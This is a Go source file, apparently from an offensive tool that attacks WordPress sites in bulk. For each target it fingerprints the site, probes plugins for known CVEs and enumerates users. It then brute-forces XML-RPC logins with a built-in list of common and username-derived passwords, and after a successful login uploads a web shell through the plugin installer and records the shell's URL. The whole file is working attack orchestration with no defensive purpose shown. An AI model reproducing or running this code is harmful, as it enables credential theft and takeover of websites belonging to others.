package main

import (
	"context"
	"strings"
	"sync"
	"time"
)

type CheckOptions struct {
	Timeout      time.Duration
	CheckPlugins bool
	CheckCVEs    bool
	BruteXMLRPC  bool
}

var sessionSeq int64
var sessionMu sync.Mutex

func nextSession() *Session {
	sessionMu.Lock()
	sessionSeq++
	n := int(sessionSeq)
	sessionMu.Unlock()
	return NewSession(n)
}

func CheckOne(ctx context.Context, target string, opt CheckOptions) CheckResult {
	out := CheckResult{Target: target, Timestamp: nowStamp(), UsersFound: []string{},
		Capabilities: []string{}, PluginsDetected: []string{}, CVEs: []CVEHit{}}
	start := time.Now()

	// Hard ceiling per target. One check makes several requests, so a black-holed
	// host could otherwise burn timeout x requests and starve the whole pool.
	if opt.Timeout > 0 {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, opt.Timeout*2+3*time.Second)
		defer cancel()
	}

	login, user, pass := ParseTarget(target)
	out.Username, out.Password = user, pass
	if strings.TrimSpace(login) == "" {
		out.Status, out.Color, out.ErrorType = "error", Colors["error"], "unknown"
		out.Error = "invalid target format"
		return out
	}
	full := normalizeURL(login)
	out.URL = full
	out.LoginURL = full
	base := baseURL(login)

	s := nextSession()
	resp, err := s.Get(ctx, full, opt.Timeout)
	if err != nil {
		out.Status, out.Color = "error", Colors["error"]
		out.ErrorType = classifyError(err, 0)
		out.Error = truncate(err.Error(), 200)
		out.ResponseTime = roundMS(start)
		return out
	}

	body := resp.Body
	out.WPVersion = detectWPVersion(body)
	out.WAF = detectWAF(resp)

	low := strings.ToLower(body)
	isWP := resp.Status == 200 || resp.Status == 401 || resp.Status == 403 ||
		strings.Contains(low, "wp-login") || strings.Contains(low, "wordpress") ||
		strings.Contains(low, "wp-content") || strings.Contains(low, "wp-admin") ||
		strings.Contains(low, `name="log"`)

	if !isWP {
		out.Status, out.Color = "invalid", Colors["invalid"]
		out.Error, out.ErrorType = "not a WordPress login page", "not_wp"
		out.ResponseTime = roundMS(start)
		return out
	}

	plugins := []string{}
	if opt.CheckPlugins {
		plugins = DetectPlugins(body)
	}
	caps := DetectCapabilities(body)

	if opt.CheckCVEs {
		for _, k := range ProbeVulnerablePlugins(ctx, s, base, opt.Timeout) {
			if !contains(plugins, k) {
				plugins = append(plugins, k)
			}
		}
		out.CVEs = ScanCVEs(ctx, s, base, plugins, opt.Timeout)
	}

	xmlrpcOK := false
	if opt.BruteXMLRPC {
		out.UsersFound = enumerateUsers(ctx, s, base, opt.Timeout)
		if user == "" || pass == "" {
			commons := []string{"admin", "password", "123456", "admin123", "root", "qwerty"}
		outer:
			for _, u := range out.UsersFound {
				cands := append([]string{u}, commons...)
				for _, p := range append(cands, u+"123", u+"2024", u+"2025", u+"@123") {
					if XMLRPCAttack(ctx, s, base, u, p, opt.Timeout) {
						user, pass = u, p
						out.Username, out.Password = u, p
						out.XMLRPCEnabled = true
						xmlrpcOK = true
						break outer
					}
				}
			}
		}
	}

	loggedIn := false
	if user != "" && pass != "" {
		loggedIn = WPLogin(ctx, s, base, user, pass, opt.Timeout)
	} else if xmlrpcOK {
		loggedIn = WPLogin(ctx, s, base, user, pass, opt.Timeout)
	}

	shellUploaded := false
	if loggedIn {
		if admin, err := s.Get(ctx, join(base, "/wp-admin/"), opt.Timeout); err == nil {
			if opt.CheckPlugins {
				for _, p := range DetectPlugins(admin.Body) {
					if !contains(plugins, p) {
						plugins = append(plugins, p)
					}
				}
			}
			caps = DetectCapabilities(admin.Body)
			if contains(caps, "plugin_install") {
				if res := UploadShellViaPlugin(ctx, s, base, opt.Timeout); res.Success {
					shellUploaded = true
					out.ShellURL = res.ShellURL
				}
			}
		}
	}

	out.PluginsDetected = plugins
	out.Capabilities = caps
	out.Status = pickPrimaryStatus(caps, plugins, out.CVEs, shellUploaded)
	if c, ok := Colors[out.Status]; ok {
		out.Color = c
	} else {
		out.Color = Colors["success"]
	}
	out.ResponseTime = roundMS(start)
	return out
}

func roundMS(start time.Time) float64 {
	d := time.Since(start)
	return float64(d.Microseconds()) / 1000.0
}

func contains(list []string, v string) bool {
	for _, x := range list {
		if x == v {
			return true
		}
	}
	return false
}
